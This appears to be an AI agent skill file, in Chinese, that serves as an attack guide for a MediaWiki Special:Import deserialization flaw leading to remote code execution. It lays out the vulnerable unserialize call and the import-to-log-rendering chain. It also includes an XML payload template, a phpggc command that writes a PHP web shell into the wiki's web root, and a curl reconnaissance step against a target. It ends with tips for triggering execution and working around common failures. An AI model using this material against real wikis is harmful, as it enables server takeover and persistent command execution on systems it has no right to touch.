---
name: mediawiki-import-deser-rce
aliases: ["wiki导入功能打反序列化", "后台导入能getshell吗", "wiki导入点怎么打出命令"]
description: "Use when MediaWiki Special:Import 反序列化到 RCE。"
version: 1.0.0
tags: [mediawiki, special-import, wikiimporter, logentrybase, extractparams, unserialize, deser, phpggc, gadget-chain, importright, 58025, cwe-502]
---

# MediaWiki Special:Import 反序列化 → RCE（CVE-2026-58025）

CVSS 9.8 · CWE-502

## 根因

`includes/Logging/LogEntryBase.php`：

```php
public static function extractParams( $blob ) {
    return unserialize( $blob );   // 没有 allowed_classes 限制
}
```

`$blob` 来自 `logging.log_params`，而该字段由**导入的 XML** 写入。

## 完整链

```
POST /wiki/Special:Import  (multipart, action=submit, source=file, xmlimportfile=<x.xml>)
→ WikiImporter::handleLogItem()
→ WikiImporter::processLogItem()
→ WikiRevision::importLogItem()        ← 写 DB，此时不反序列化
→ 之后任何日志渲染触发 DatabaseLogEntry::getParameters()
→ LogEntryBase::extractParams() → unserialize() → gadget chain → RCE as www-data
```

**反序列化不在导入时，而在之后某次日志渲染**。导入成功 ≠ 立即执行，要再踩一页（`Special:Log`）。

## Payload

```xml
<mediawiki xmlns="http://www.mediawiki.org/xml/export-0.11/">
  <logitem>
    <type>test</type>
    <action>test</action>
    <params>a:1:{s:3:"foo";O:8:"<GADGET_CLASS>":N:{...}}</params>
  </logitem>
</mediawiki>
```

gadget 生成：
```bash
phpggc -l | grep -i mediawiki
phpggc MediaWiki/XXX file_put_contents /var/www/html/wiki/s.php '<?=system($_GET[0]);?>'
```

本地 PoC：`TGSEC-Qtzuu/domains/0day-exploits/cve/CVE-2026-58025/`

## 前置：import 权限

`Special:Import` 需要 `import` 权限（默认 sysop）。但常见路径：
1. wiki 开了“允许上传导入”且对普通用户开放
2. 已有低权账号能改 group 配置
3. 企业内 wiki 常把全部注册用户加进 sysop

判：
```bash
curl -sk 'https://T/wiki/api.php?action=query&meta=siteinfo&siprop=usergroups&format=json' \
  | python3 -c "import sys,json;d=json.load(sys.stdin);print(json.dumps(d.get('query',{}).get('usergroups',[]),ensure_ascii=False))" | head -c 900
```

## 判据

- L1 可达：`GET /wiki/Special:Import` 返 200 且不是登录页
- L2 写库：导入后 `Special:Log` 出现 `test/test` 条目
- L3 执行：写文件链最稳，然后访问 shell

## 坑

- XML 必须有合法 `<siteinfo>` / `<page>` 骨架，只给 `<logitem>` 会被拒。先 export 一条真日志再改 `<params>`。
- `$wgMaxUploadSize` 默认 100KB，payload 要小。
- 导入后没人访问就一直不执行，主动去踩。
- PHP 8.1+ 的 readonly/inherited 变化会让旧 gadget chain 失效，用与目标 PHP 版本匹配的 phpggc chain。

## 关联

`php-framework-debug-leak-pentest`、`web-sec`、`2026-multi-product-1day-pack`、`php-2026-11-critical-wave`。
